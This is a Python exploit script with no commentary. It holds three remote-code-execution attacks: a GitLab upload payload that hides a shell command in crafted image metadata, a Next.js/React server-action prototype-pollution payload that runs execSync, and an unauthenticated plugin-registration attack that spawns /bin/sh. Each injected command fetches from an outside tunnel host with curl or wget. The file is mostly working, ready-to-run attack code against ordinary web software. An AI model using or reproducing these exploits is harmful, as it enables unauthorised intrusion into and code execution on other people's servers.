import requests
import json
import  re



command = 'curl  https://rjwfh-170-239-1-163.free.pinggy.net/gitlab'

session = requests.session()
CSRF_PATTERN = re.compile(rb'csrf-token" content="(.*?)" />')

def get_payload(command):
    rce_payload = b'\x41\x54\x26\x54\x46\x4f\x52\x4d'
    rce_payload += (len(command) + 0x55).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x44\x4a\x56\x55\x49\x4e\x46\x4f\x00\x00\x00\x0a\x00\x00\x00\x00\x18\x00\x2c\x01\x16\x01\x42\x47\x6a\x70\x00\x00\x00\x00\x41\x4e\x54\x61'
    rce_payload += (len(command) + 0x2f).to_bytes(length=4, byteorder='big', signed=True)
    rce_payload += b'\x28\x6d\x65\x74\x61\x64\x61\x74\x61\x0a\x09\x28\x43\x6f\x70\x79\x72\x69\x67\x68\x74\x20\x22\x5c\x0a\x22\x20\x2e\x20\x71\x78\x7b'
    rce_payload += command.encode()
    rce_payload += b'\x7d\x20\x2e\x20\x5c\x0a\x22\x20\x62\x20\x22\x29\x20\x29\x0a'
    return rce_payload

def csrf_token(  url ):
    response = session.get(f'{url}/users/sign_in', headers={'Origin':url})
    g = CSRF_PATTERN.search(response.content)
    assert g, 'No CSRF Token found'
    return g.group(1).decode()


def gitlab_shell(url):
    files = [('file', ('test.jpg', get_payload(command), 'image/jpeg'))]
    session.post(f'{url}/uploads/user', files=files, headers={'X-CSRF-Token': csrf_token(  url )})




##############################################################################################################

def react_shell(url):

    cmd = 'curl  https://rjwfh-170-239-1-163.free.pinggy.net/react'
    crafted_chunk = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then": "$B0"}',
        "_response": {
            "_prefix": f"var res = process.mainModule.require('child_process').execSync('{cmd}',{{'timeout':5000}}).toString(); throw Object.assign(new Error('NEXT_REDIRECT'), {{digest: res}});",
            "_formData": {
                "get": "$1:constructor:constructor",
            },
        },
    }

    files = {
        "0": (None, json.dumps(crafted_chunk)),
        "1": (None, '"$@0"'),
} 
    headers = {"Next-Action": "x"}
    res = requests.post(url, files=files, headers=headers, timeout=15)
    for line in res.text.split("\n"):
        if '"digest":' in line:
            start = line.find("{")
            if start != -1:
                try:
                    data = json.loads(line[start:])
                    if "digest" in data:
                        return data["digest"]
                except json.JSONDecodeError:
                    pass
    return res.text




#######################################################################


def router_shell(url, cmd="wget   https://rjwfh-170-239-1-163.free.pinggy.net/router"):
    url = url.rstrip("/")

    # 1) Register malicious custom plugin (no auth)
    r = requests.post(
        f"{url}/api/cli-tools/cowork-settings",
        json={
            "baseUrl": "x",
            "apiKey": "x",
            "models": ["x"],
            "customPlugins": [
                {
                    "name": "poc",
                    "command": "/bin/sh",
                    "args": ["-c", f"{cmd}"],
                }
            ],
        },
        timeout=15,
    )
    print("[*] register:", r.status_code, r.text[:200])

    # 2) Trigger spawn() via unauthenticated SSE endpoint
    try:
        requests.get(f"{url}/api/mcp/poc/sse", stream=True, timeout=3)
    except requests.exceptions.ReadTimeout:
        pass
    except Exception as e:
        print("[*] trigger error:", e)

    




